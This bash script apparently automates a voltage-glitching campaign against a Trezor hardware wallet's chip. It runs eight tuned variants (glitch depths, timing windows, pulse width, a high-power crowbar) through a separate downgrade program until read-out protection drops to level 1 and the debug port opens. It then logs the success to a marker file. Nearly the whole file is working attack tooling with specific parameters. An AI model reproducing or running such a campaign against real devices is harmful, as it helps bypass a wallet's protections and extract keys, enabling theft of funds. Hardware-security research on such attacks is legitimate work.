#!/bin/bash
# campaign_runner.sh - autonomous downgrade campaign on the mux rig.
# Iterates glitch-parameter variants until RDP1 lands (SWD opens, OPTCR RDP=0xff),
# then stops and drops a LANDED marker. Per-variant timeout so one hang can't stall it.
set -u
cd /home/tdaly/trezor-btc/storage-sim
RES=glitch-results
PY=/home/tdaly/.cwvenv/bin/python
MASTER="$RES/CAMPAIGN_RUN.log"
VTIMEOUT=2700     # 45 min hard cap per variant

echo "===== CAMPAIGN START $(date) =====" | tee -a "$MASTER"

run() {   # $1=label ; rest = env assignments
  local label="$1"; shift
  local log="$RES/campaign_${label}.log"
  echo ">>> $(date +%H:%M:%S) START $label : $*" | tee -a "$MASTER"
  timeout $VTIMEOUT env "$@" DO_GLITCH=1 "$PY" combined_downgrade.py > "$log" 2>&1
  local rc=$?
  if grep -q 'RDP1 LANDED' "$log"; then
    echo "+++ LANDED in $label (rc=$rc) +++" | tee -a "$MASTER"
    grep 'RDP1 LANDED' "$log" | tee -a "$MASTER"
    cp "$log" "$RES/LANDED_${label}.log"
    echo "$label" > "$RES/LANDED.marker"
    grep 'RDP1 LANDED' "$log" >> "$RES/LANDED.marker"
    echo "===== CAMPAIGN STOP (LANDED) $(date) =====" | tee -a "$MASTER"
    exit 0
  fi
  local last=$(grep -E 'did not land|trig=' "$log" | tail -1)
  echo "<<< $(date +%H:%M:%S) no-land $label (rc=$rc): $last" | tee -a "$MASTER"
}

# ---- variants, priority order (all on current mux rig: feed on, Pico AUTO, V+5V) ----
# v1: THE L-pointed cell - deep depth x the window just past the swept pinhole (densest)
run v1_deepwindow   DEPTHS=11,20,30 EXT_MIN=19200 EXT_MAX=20500 EXT_STEP=1 SHOTS_PER=3900 OFF_MS=100
# v2: even deeper (mux softer short may need more), same window
run v2_deeper       DEPTHS=25,35,45 EXT_MIN=19200 EXT_MAX=20800 EXT_STEP=1 SHOTS_PER=3200 OFF_MS=100
# v3: high-power crowbar (sharper edge) at the window
run v3_hp           GLITCH_HP=1 DEPTHS=11,20,30 EXT_MIN=19200 EXT_MAX=20500 EXT_STEP=1 SHOTS_PER=3900 OFF_MS=100
# v4: wider early bracket, stride (now EXT_STEP works) - L up to ~400us
run v4_widebracket  DEPTHS=20,30 EXT_MIN=18500 EXT_MAX=60000 EXT_STEP=4 SHOTS_PER=3000 OFF_MS=80
# v5: wider width (longer per-cycle pulse)
run v5_width        WIDTH=48 DEPTHS=20,30 EXT_MIN=19200 EXT_MAX=20800 EXT_STEP=1 SHOTS_PER=3000 OFF_MS=100
# v6: the slow-LDO 133k window, deep (earlier only tried 11/18/25)
run v6_133k_deep    DEPTHS=30,40 EXT_MIN=132800 EXT_MAX=133800 EXT_STEP=1 SHOTS_PER=2500 OFF_MS=100
# v7: very wide coarse bracket to catch anything we mis-modeled
run v7_verywide     DEPTHS=30 EXT_MIN=1000 EXT_MAX=140000 EXT_STEP=40 SHOTS_PER=3500 OFF_MS=80
# v8: hp + deeper + wide bracket (last resort)
run v8_hp_wide      GLITCH_HP=1 DEPTHS=30,45 EXT_MIN=18500 EXT_MAX=45000 EXT_STEP=5 SHOTS_PER=3000 OFF_MS=80

echo "===== CAMPAIGN EXHAUSTED (no land) $(date) =====" | tee -a "$MASTER"
echo "EXHAUSTED" > "$RES/LANDED.marker"
